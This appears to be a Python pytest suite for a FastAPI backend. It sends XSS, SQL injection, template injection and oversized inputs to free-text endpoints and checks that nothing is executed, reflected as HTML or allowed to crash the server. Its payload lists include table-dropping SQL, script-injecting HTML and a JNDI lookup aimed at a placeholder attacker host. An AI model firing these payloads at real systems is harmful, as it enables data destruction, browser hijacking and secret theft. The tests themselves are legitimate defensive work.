"""Wave 5 M5 · API 层注入/超长输入加固套件（与前端 chaos E2E 配套）。

红线矩阵（与 M2 渗透套件同风格，全程内存后端，不触碰真实 brain/OpenViking/PG）：

- 注入面（XSS / SQL 注入 / 模板注入）×核心自由文本端点：chat 文本
  （``/api/v1/chat/text``）、行动计划（``/api/v1/plans`` 创建+编辑）、孩子情况
  转写（``/api/v1/sessions/{id}/messages``，本后端的孩子资料自由文本入口）、
  账单备注（``/api/v1/billing/proofs``）、告警上报（``/api/v1/emergency/trigger``
  与 ``/api/v1/admin/alerts/internal-report`` 的 reason_code 白名单、
  ``handled_note``）、手机号登录（``phone_e164``）→ 每一次都必须 <500，
  要么 4xx 拒绝要么原样转义存储；响应永远是 ``application/json``（或 chat 的
  SSE），不存在 text/html 反射面；``{{7*7}}`` 绝不变成 ``49``。
- SQL 注入风暴后数据面完好：``'; DROP TABLE users;--`` 打满所有字段后
  users 数据一行不丢、phone_index 不损坏、所有表仍可写（内存模式下以
  ``default_store`` 断言；PG 模式追加 information_schema 表集合前后对比）。
- 超长输入（3000 / 10000 字符）：chat 消息在代理层被钳到 ≤2000 再转发；
  其余字段 <500 且原样或 4xx，绝不 500。
- 断网/降级语义：brain 不可达（connection refused）、中途断流、上游超时
  （monkeypatch 抛 ``TimeoutException``）→ chat 文本立即（<10s）返回 200 SSE
  且带明确 ``BRAIN_UNAVAILABLE`` 错误码 + ``[DONE]`` 终止帧，不 hang、不
  500 crash；``BRAIN_INTERNAL_TOKEN`` 未配置仍是 503 ``BRAIN_NOT_CONFIGURED``；
  正常 SSE 透传路径不被加固补丁破坏（回归保护）。
"""
from __future__ import annotations

import json
import time

import httpx
import pytest
from fastapi.testclient import TestClient

import minna.api.app as app_module
from minna.db.session import is_pg_enabled
from minna.shared.contracts import hash_text
from minna.shared.store import default_store
from tests.conftest import login_and_consent

# ---------------------------------------------------------------------------
# Payload 军火库
# ---------------------------------------------------------------------------

XSS_PAYLOADS: tuple[str, ...] = (
    "<script>alert(1)</script>",
    '<img src=x onerror=alert(1)>',
    '"><svg/onload=alert(1)>',
    '<a href="javascript:alert(1)">点我领奖</a>',
)

SQLI_PAYLOADS: tuple[str, ...] = (
    "' OR 1=1 --",
    "'; DROP TABLE users;--",
    "1' AND (SELECT count(*) FROM users)>0 --",
    '" OR ""="',
    "'; TRUNCATE TABLE minute_ledger;--",
)

TPL_PAYLOADS: tuple[str, ...] = (
    "${jndi:ldap://attacker/x}",
    "{{7*7}}",
    "${7*7}",
    "{{ constructor.constructor('return process.env')() }}",
)

DEAD_TABLE_SQL = "'; DROP TABLE users;--"


def _oversized(chars: int, seed: str = "<script>alert(1)</script>' OR 1=1 --") -> str:
    """A payload-dense string of exactly ``chars`` characters (not plain 'A's)."""
    return (seed * (chars // len(seed) + 1))[:chars]


ALL_INJECTION_PAYLOADS: tuple[str, ...] = XSS_PAYLOADS + SQLI_PAYLOADS + TPL_PAYLOADS

# 模板求值的指纹：出现即意味着注入被执行而不是原样存储。
EVAL_FINGERPRINTS = ("49", "14")


# ---------------------------------------------------------------------------
# 通用小工具
# ---------------------------------------------------------------------------


def _login_parent(client: TestClient, phone: str = "+8613610000001") -> dict[str, str]:
    _, headers = login_and_consent(client, phone=phone)
    return headers


def _login_ops(client: TestClient, phone: str = "+8613610000009") -> dict[str, str]:
    _, headers = login_and_consent(client, phone=phone, role="ops")
    return headers


def _admit_audio(client: TestClient, headers: dict[str, str]) -> str:
    res = client.post("/api/v1/sessions/admit", json={"mode": "audio_only"}, headers=headers)
    assert res.status_code == 200, res.text
    return res.json()["session_id"]


def _save_plan_raw(
    client: TestClient, headers: dict[str, str], title: str, detail: str = "陪读绘本"
):
    return client.post(
        "/api/v1/plans",
        json={"session_id": "ses_seed", "title": title, "detail": detail, "opt_in_confirmed": True},
        headers=headers,
    )


def _assert_not_5xx(res, surface: str) -> None:
    assert res.status_code < 500, f"{surface} -> {res.status_code} {res.text[:200]}"


def _assert_json_surface(res) -> None:
    """Pure JSON API: injection input must never be reflected as executable HTML."""
    assert res.headers["content-type"].startswith("application/json"), res.headers


def _assert_stored_verbatim(stored: str, sent: str) -> None:
    """Stored exactly as sent — sanitized/refused elsewhere, never interpreted."""
    assert stored == sent, f"存储被改写: {stored!r} != {sent!r}"
    for fingerprint in EVAL_FINGERPRINTS:
        assert fingerprint not in stored


def _brain_down(monkeypatch) -> None:
    """Point the chat proxy at an instantly-refused port (no real brain)."""
    monkeypatch.setattr(app_module, "BRAIN_BASE", "http://127.0.0.1:1")
    monkeypatch.setenv("BRAIN_INTERNAL_TOKEN", "test-internal-token")


def _users_alive() -> None:
    """Memory-mode stand-in for 'PG 的 users 表仍存在且可查询'。

    一行未丢 + phone_index 未损坏 + 仍然可登录（= users 存储仍可读写）。
    """
    assert default_store.users, "users 存储被清空"
    for user in default_store.users.values():
        assert user.get("phone_e164")
        assert default_store.phone_index.get(user["phone_e164"]) == user["id"]


def _pg_tables(client_unneeded=None) -> set[str] | None:
    """PG 模式下返回 public schema 的表名集合；内存模式返回 None。"""
    if not is_pg_enabled():
        return None
    from sqlalchemy import text

    from minna.db.session import get_engine

    with get_engine().connect() as conn:
        rows = conn.execute(
            text("SELECT table_name FROM information_schema.tables WHERE table_schema='public'")
        ).fetchall()
    return {r[0] for r in rows}


# ---------------------------------------------------------------------------
# a) XSS：核心文本面永无 500、无 HTML 反射面、原样转义存储
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("payload", XSS_PAYLOADS)
def test_xss_in_action_plan_is_stored_verbatim_as_json(client, payload):
    headers = _login_parent(client)
    res = _save_plan_raw(client, headers, title=payload, detail=payload)
    _assert_not_5xx(res, f"plans title={payload!r}")
    _assert_json_surface(res)
    assert res.json()["saved"] is True

    listed = client.get("/api/v1/plans", headers=headers).json()["plans"]
    stored = [p for p in listed if p["title"] == payload]
    assert stored, f"payload 未按原样回读: {[p['title'] for p in listed]}"
    _assert_stored_verbatim(stored[0]["title"], payload)
    _assert_stored_verbatim(stored[0]["detail"], payload)


@pytest.mark.parametrize("payload", XSS_PAYLOADS)
def test_xss_in_child_transcript_and_billing_note_stays_literal(client, payload):
    """孩子资料自由文本入口 = 会话转写 content + 账单备注 note。"""
    headers = _login_parent(client)
    sid = _admit_audio(client, headers)

    msg = client.post(
        f"/api/v1/sessions/{sid}/messages", json={"content": payload}, headers=headers
    )
    _assert_not_5xx(msg, f"messages content={payload!r}")
    _assert_json_surface(msg)
    _assert_stored_verbatim(msg.json()["content"], payload)
    rows = [m for m in default_store.chat_messages if m["session_id"] == sid]
    assert rows and rows[-1]["content"] == payload

    proof = client.post(
        "/api/v1/billing/proofs",
        json={"storage_key": "proofs/r.png", "requested_seconds": 600, "note": payload},
        headers=headers,
    )
    _assert_not_5xx(proof, f"billing note={payload!r}")
    # 隐私红线：note 明文永不落库，只有哈希指纹（因此也谈不上被注入执行）。
    mine = client.get("/api/v1/billing/me", headers=headers).json()["proofs"]
    assert mine and mine[0]["note_fp"] == hash_text(payload)
    assert payload not in json.dumps(default_store.payment_proofs, ensure_ascii=False)


# ---------------------------------------------------------------------------
# b) SQL 注入：写入/读取全链路 <500，users 表绝不被 DROP
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("payload", SQLI_PAYLOADS)
def test_sql_injection_in_plans_cannot_drop_leak_or_corrupt(client, payload):
    headers = _login_parent(client)
    seed = _save_plan_raw(client, headers, title="正常计划").json()["plan"]["id"]

    res = _save_plan_raw(client, headers, title=payload)
    _assert_not_5xx(res, f"plans title={payload!r}")
    _assert_json_surface(res)

    # 注入串只是普通文本落库，正常行毫发无损，写入路径未被破坏。
    titles = [p["title"] for p in client.get("/api/v1/plans", headers=headers).json()["plans"]]
    assert seed and titles.count("正常计划") == 1
    follow_up = _save_plan_raw(client, headers, title="注入后仍可写")
    _assert_not_5xx(follow_up, "post-injection write")
    assert follow_up.json()["saved"] is True


def test_drop_table_users_storm_across_every_text_field_leaves_users_alive(
    client, monkeypatch
):
    """``'; DROP TABLE users;--`` 打满全部自由文本字段 → 数据面完好。

    内存模式断言 default_store（users 行不丢、phone_index 不坏、账本仍可写）；
    PG 模式追加 information_schema 表集合注入前后一致（users 表仍存在）。
    """
    parent = _login_parent(client)
    ops = _login_ops(client)
    victim_id, _ = login_and_consent(client, phone="+8613610000042")
    sid = _admit_audio(client, parent)
    tables_before = _pg_tables()

    surfaces: list[tuple[str, object]] = [
        ("plan_title", lambda: _save_plan_raw(client, parent, title=DEAD_TABLE_SQL)),
        ("plan_detail", lambda: _save_plan_raw(client, parent, title="x", detail=DEAD_TABLE_SQL)),
        ("transcript", lambda: client.post(
            f"/api/v1/sessions/{sid}/messages", json={"content": DEAD_TABLE_SQL}, headers=parent)),
        ("billing_note", lambda: client.post(
            "/api/v1/billing/proofs",
            json={"storage_key": "p.png", "requested_seconds": 60, "note": DEAD_TABLE_SQL},
            headers=parent)),
        ("trigger_category", lambda: client.post(
            "/api/v1/emergency/trigger",
            json={"trigger_category": DEAD_TABLE_SQL}, headers=parent)),
        ("handled_note", lambda: client.patch(
            "/api/v1/admin/alerts/alt_fake",
            json={"status": "acknowledged", "handled_note": DEAD_TABLE_SQL}, headers=ops)),
        ("phone_e164", lambda: client.post(
            "/api/v1/auth/sms/verify",
            json={"phone_e164": DEAD_TABLE_SQL, "otp_code": "123456"})),
    ]
    for name, attack in surfaces:
        res = attack()
        _assert_not_5xx(res, f"{name} <- {DEAD_TABLE_SQL!r}")

    # users 数据一行未丢、索引未损坏、且服务仍可用（= 表仍存在仍可查）。
    assert victim_id in default_store.users
    _users_alive()
    assert client.get("/api/v1/ledger/me", headers=parent).status_code == 200

    if tables_before is not None:
        tables_after = _pg_tables()
        assert tables_after == tables_before, "PG 表集合在注入风暴后发生变化"
        assert "users" in tables_after


def test_injected_phone_e164_cannot_corrupt_user_index(client):
    """注入串/超长串冒充手机号登录：不得 500，不得破坏既有用户索引。"""
    existing = _login_parent(client)
    users_before = set(default_store.users)

    hostile_phones = ["' OR 1=1 --", "'; DROP TABLE users;--", "+8613<script>"] + [
        _oversized(n) for n in (3000, 10000)
    ]
    for phone in hostile_phones:
        res = client.post(
            "/api/v1/auth/sms/verify",
            json={"phone_e164": phone, "otp_code": "123456"},
        )
        _assert_not_5xx(res, f"phone={phone[:40]!r}...")

    _users_alive()
    assert set(default_store.users) >= users_before - {""}
    assert client.get("/api/v1/ledger/me", headers=existing).status_code == 200
    # 正常手机号登录在风暴后依旧工作（users 写路径完好）。
    _, fresh = login_and_consent(client, phone="+8613610000043")
    assert client.get("/api/v1/ledger/me", headers=fresh).status_code == 200


# ---------------------------------------------------------------------------
# c) 模板注入：{{7*7}} 永不变 49，jndi 串原样落库
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("payload", TPL_PAYLOADS)
def test_template_injection_in_plan_title_is_never_evaluated(client, payload):
    headers = _login_parent(client)
    saved = _save_plan_raw(client, headers, title=payload)
    _assert_not_5xx(saved, f"plans title={payload!r}")

    # M8 回访问候把 title 拼进模板：只能原样引用，绝不能被 format 求值。
    greeting = client.get("/api/v1/plans/return-greeting", headers=headers).json()
    assert payload in greeting["greeting_zh"], greeting
    for fingerprint in EVAL_FINGERPRINTS:
        assert fingerprint not in greeting["greeting_zh"]


@pytest.mark.parametrize("payload", TPL_PAYLOADS)
def test_template_payloads_across_fields_stay_literal(client, payload):
    headers = _login_parent(client)
    sid = _admit_audio(client, headers)

    msg = client.post(
        f"/api/v1/sessions/{sid}/messages", json={"content": payload}, headers=headers
    )
    _assert_not_5xx(msg, f"messages content={payload!r}")
    _assert_json_surface(msg)
    _assert_stored_verbatim(msg.json()["content"], payload)

    note = client.post(
        "/api/v1/billing/proofs",
        json={"storage_key": "p.png", "requested_seconds": 60, "note": payload},
        headers=headers,
    )
    _assert_not_5xx(note, f"billing note={payload!r}")
    # note 只落哈希指纹：明文与求值结果都不入库。
    stored_note = client.get("/api/v1/billing/me", headers=headers).json()["proofs"][0]["note_fp"]
    assert stored_note == hash_text(payload)


# ---------------------------------------------------------------------------
# d) 超长输入：chat 钳制 ≤2000，其余字段拒绝或原样，绝不 500
# ---------------------------------------------------------------------------


def _fake_brain(monkeypatch, *, capture: list | None = None, chunks=None, die_after=None):
    """Replace the proxy's httpx client with an in-process fake brain.

    - ``capture``: 记录转发到 brain 的 JSON body（验证钳制）。
    - ``chunks``: 正常 SSE 字节流（回归透传）。
    - ``die_after``: yield 前几个 chunk 后抛 ReadError（中途断流）。
    """

    class _Stream:
        def __init__(self, payload_chunks):
            self._chunks = payload_chunks

        async def __aenter__(self):
            return self

        async def __aexit__(self, *exc):
            return False

        async def aiter_bytes(self):
            for sent, chunk in enumerate(self._chunks):
                if die_after is not None and sent >= die_after:
                    raise httpx.ReadError("simulated mid-stream drop")
                yield chunk

    class _Client:
        def __init__(self, *args, **kwargs):
            pass

        async def __aenter__(self):
            return self

        async def __aexit__(self, *exc):
            return False

        def stream(self, method, url, headers=None, json=None):
            if capture is not None:
                capture.append(json)
            payload = chunks if chunks is not None else []
            return _Stream(payload)

    monkeypatch.setattr(app_module.httpx, "AsyncClient", _Client)


def test_oversized_chat_message_is_clamped_before_proxying(client, monkeypatch):
    """3000/10000 字符消息：代理层钳到 ≤2000 再转发 brain，全程无 500。"""
    _brain_down(monkeypatch)
    sent_bodies: list = []
    _fake_brain(monkeypatch, capture=sent_bodies, chunks=[b"data: [DONE]\n\n"])
    headers = _login_parent(client)

    for size in (3000, 10000):
        res = client.post("/api/v1/chat/text", json={"message": _oversized(size)}, headers=headers)
        _assert_not_5xx(res, f"chat message len={size}")
        assert res.status_code == 200

    assert len(sent_bodies) == 2
    for body in sent_bodies:
        content = body["messages"][0]["content"]
        assert len(content) <= 2000, f"转发长度 {len(content)} 超过钳制线"


def test_oversized_free_text_fields_never_500_and_stay_verbatim(client):
    """3000/10000 字符打行动计划/转写/账单备注/告警备注：<500，原样或拒绝。"""
    parent = _login_parent(client)
    ops = _login_ops(client)
    sid = _admit_audio(client, parent)

    for size in (3000, 10000):
        blob = _oversized(size)

        plan = _save_plan_raw(client, parent, title=blob)
        _assert_not_5xx(plan, f"plan title len={size}")
        if plan.status_code == 200:
            titles = [p["title"] for p in client.get("/api/v1/plans", headers=parent).json()["plans"]]
            assert blob in titles, "超长标题被静默改写"

        msg = client.post(
            f"/api/v1/sessions/{sid}/messages", json={"content": blob}, headers=parent
        )
        _assert_not_5xx(msg, f"transcript len={size}")
        if msg.status_code == 200:
            assert msg.json()["content"] == blob

        note = client.post(
            "/api/v1/billing/proofs",
            json={"storage_key": "p.png", "requested_seconds": 60, "note": blob},
            headers=parent,
        )
        _assert_not_5xx(note, f"billing note len={size}")

        alert = client.patch(
            "/api/v1/admin/alerts/alt_fake",
            json={"status": "acknowledged", "handled_note": blob},
            headers=ops,
        )
        _assert_not_5xx(alert, f"handled_note len={size}")

    _users_alive()


# ---------------------------------------------------------------------------
# e) 告警上报：reason_code/trigger_category 白名单拒绝注入，备注原样
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("payload", ALL_INJECTION_PAYLOADS)
def test_emergency_trigger_category_whitelist_rejects_injection(client, payload):
    headers = _login_parent(client)
    res = client.post(
        "/api/v1/emergency/trigger", json={"trigger_category": payload}, headers=headers
    )
    _assert_not_5xx(res, f"trigger_category={payload!r}")
    assert res.status_code == 400
    assert res.json()["detail"]["code"] == "INVALID_REASON_CODE"
    # 白名单拒绝在写入前发生：零 alert 落库。
    assert default_store.safety_alerts == {}


def test_internal_alert_report_whitelist_and_user_id_injection(client, monkeypatch):
    """brain 告警通道：reason_code 注入 401/400 拒绝；token 合法时 user_id
    注入串只能作为普通文本 id 存在，绝无 500。"""
    monkeypatch.setenv("MINNA_CORE_INTERNAL_TOKEN", "core-internal-token")
    headers = {"X-Internal-Token": "core-internal-token"}

    for payload in ALL_INJECTION_PAYLOADS:
        bad_reason = client.post(
            "/api/v1/admin/alerts/internal-report",
            json={"user_id": "u1", "reason_code": payload},
            headers=headers,
        )
        _assert_not_5xx(bad_reason, f"reason_code={payload!r}")
        assert bad_reason.status_code == 400
        assert bad_reason.json()["detail"]["code"] == "INVALID_REASON_CODE"

    ok = client.post(
        "/api/v1/admin/alerts/internal-report",
        json={"user_id": "' OR 1=1 --", "reason_code": "child_at_risk"},
        headers=headers,
    )
    _assert_not_5xx(ok, "user_id injection")
    assert ok.status_code == 200
    # 告警只落 reason_code，不落任何注入串到类型字段。
    alerts = list(default_store.safety_alerts.values())
    assert alerts[0]["trigger_category"] == "child_at_risk"


@pytest.mark.parametrize("payload", ALL_INJECTION_PAYLOADS)
def test_alert_handled_note_is_stored_verbatim_as_json(client, payload):
    parent = _login_parent(client)
    ops = _login_ops(client)
    alert = client.post(
        "/api/v1/emergency/trigger",
        json={"trigger_category": "child_at_risk"},
        headers=parent,
    )
    assert alert.status_code == 200
    alert_id = alert.json()["alert_id"]

    res = client.patch(
        f"/api/v1/admin/alerts/{alert_id}",
        json={"status": "acknowledged", "handled_note": payload},
        headers=ops,
    )
    _assert_not_5xx(res, f"handled_note={payload!r}")
    _assert_json_surface(res)
    assert res.json()["alert"]["handled_note"] == payload

    listed = client.get("/api/v1/admin/alerts", headers=ops).json()["alerts"]
    stored = next(a for a in listed if a["id"] == alert_id)
    _assert_stored_verbatim(stored["handled_note"], payload)


# ---------------------------------------------------------------------------
# f) 断网/降级语义：brain 不可达 → 明确错误码，不 hang 不 crash
# ---------------------------------------------------------------------------


def test_brain_unreachable_degrades_with_explicit_error_code(client, monkeypatch):
    """connection refused：立即 200 SSE + BRAIN_UNAVAILABLE + [DONE]，绝不 crash。"""
    _brain_down(monkeypatch)
    headers = _login_parent(client)

    started = time.monotonic()
    res = client.post("/api/v1/chat/text", json={"message": "孩子不肯睡觉"}, headers=headers)
    elapsed = time.monotonic() - started

    assert res.status_code == 200
    assert res.headers["content-type"].startswith("text/event-stream")
    body = res.text
    assert "BRAIN_UNAVAILABLE" in body
    assert "data: [DONE]" in body
    assert elapsed < 10, f"降级耗时 {elapsed:.2f}s，疑似 hang"


def test_brain_mid_stream_drop_still_terminates_cleanly(client, monkeypatch):
    """流到一半断开：已透传的 chunk 保留，随后补 BRAIN_UNAVAILABLE + [DONE]。"""
    _brain_down(monkeypatch)
    half = [
        b'data: {"choices":[{"index":0,"delta":{"content":"\xe6\x88\x91"},"finish_reason":null}]}\n\n',
        b'data: {"choices":[{"index":0,"delta":{"content":"\xe7\x90\x86"},"finish_reason":null}]}\n\n',
        b'data: {"choices":[{"index":0,"delta":{"content":"\xe5\x9c\xa8"},"finish_reason":null}]}\n\n',
    ]
    _fake_brain(monkeypatch, chunks=half, die_after=2)
    headers = _login_parent(client)

    res = client.post("/api/v1/chat/text", json={"message": "怎么陪玩"}, headers=headers)
    assert res.status_code == 200
    assert b"\xe6\x88\x91" in res.content  # 前半截已透传
    assert "BRAIN_UNAVAILABLE" in res.text
    assert "data: [DONE]" in res.text


def test_brain_timeout_degrades_instead_of_hanging(client, monkeypatch):
    """上游超时（monkeypatch 抛 TimeoutException 模拟断网慢死）：立即降级。"""
    _brain_down(monkeypatch)

    class _HangingStream:
        async def __aenter__(self):
            raise httpx.TimeoutException("simulated upstream hang")

        async def __aexit__(self, *exc):
            return False

    class _HangingClient:
        def __init__(self, *args, **kwargs):
            pass

        async def __aenter__(self):
            return self

        async def __aexit__(self, *exc):
            return False

        def stream(self, method, url, headers=None, json=None):
            return _HangingStream()

    monkeypatch.setattr(app_module.httpx, "AsyncClient", _HangingClient)
    headers = _login_parent(client)

    started = time.monotonic()
    res = client.post("/api/v1/chat/text", json={"message": "在吗"}, headers=headers)
    assert time.monotonic() - started < 10, "超时场景 hang 住未降级"
    assert res.status_code == 200
    assert "BRAIN_UNAVAILABLE" in res.text and "data: [DONE]" in res.text


def test_chat_without_internal_token_is_503_configured_error(client, monkeypatch):
    """token 未配置：503 BRAIN_NOT_CONFIGURED（确定性错误码，不是 500/hang）。"""
    monkeypatch.delenv("BRAIN_INTERNAL_TOKEN", raising=False)
    headers = _login_parent(client)

    res = client.post("/api/v1/chat/text", json={"message": "你好"}, headers=headers)
    assert res.status_code == 503
    assert res.json()["detail"]["code"] == "BRAIN_NOT_CONFIGURED"


def test_healthy_brain_stream_relay_unaffected_by_hardening(client, monkeypatch):
    """回归保护：正常 brain SSE 原样透传，加固补丁不吞正常流。"""
    _brain_down(monkeypatch)
    normal = [
        b'data: {"choices":[{"index":0,"delta":{"content":"ok"},"finish_reason":null}]}\n\n',
        b'data: {"choices":[{"index":0,"delta":{},"finish_reason":"stop"}]}\n\n',
        b"data: [DONE]\n\n",
    ]
    _fake_brain(monkeypatch, chunks=normal)
    headers = _login_parent(client)

    res = client.post("/api/v1/chat/text", json={"message": "正常问题"}, headers=headers)
    assert res.status_code == 200
    assert res.content == b"".join(normal)
    assert "BRAIN_UNAVAILABLE" not in res.text


# ---------------------------------------------------------------------------
# g) 全局反射面：任何 payload 在任何探测端点都不会得到 text/html
# ---------------------------------------------------------------------------


def test_no_probe_endpoint_ever_reflects_html(client):
    """全 payload × 代表端点扫描：content-type 永远是 JSON（或 4xx JSON 错误）。"""
    parent = _login_parent(client)
    ops = _login_ops(client)
    sid = _admit_audio(client, parent)
    probes: list[tuple[str, str, dict | None, dict[str, str]]] = []
    for payload in ALL_INJECTION_PAYLOADS + (_oversized(3000),):
        probes += [
            ("POST", "/api/v1/chat/text", {"message": payload}, {**parent}),
            ("POST", "/api/v1/plans",
             {"session_id": "s", "title": payload, "detail": payload, "opt_in_confirmed": True},
             parent),
            ("POST", f"/api/v1/sessions/{sid}/messages", {"content": payload}, parent),
            ("POST", "/api/v1/emergency/trigger", {"trigger_category": payload}, parent),
            ("PATCH", "/api/v1/admin/alerts/alt_x", {"status": "open", "handled_note": payload}, ops),
            ("POST", "/api/v1/auth/sms/verify", {"phone_e164": payload, "otp_code": "123456"}, {}),
        ]
    for method, url, body, headers in probes:
        res = client.request(method, url, json=body, headers=headers)
        label = body["message"] if "message" in body else next(iter(body.values()))
        # 503 是确定性降级码（chat 无 token），除此之外绝不允许任何 5xx。
        assert res.status_code < 500 or res.status_code == 503, (
            f"{method} {url} payload={label!r} -> {res.status_code}"
        )
        assert not res.headers["content-type"].startswith("text/html"), (
            f"{method} {url} 反射出 HTML: {res.headers['content-type']}"
        )
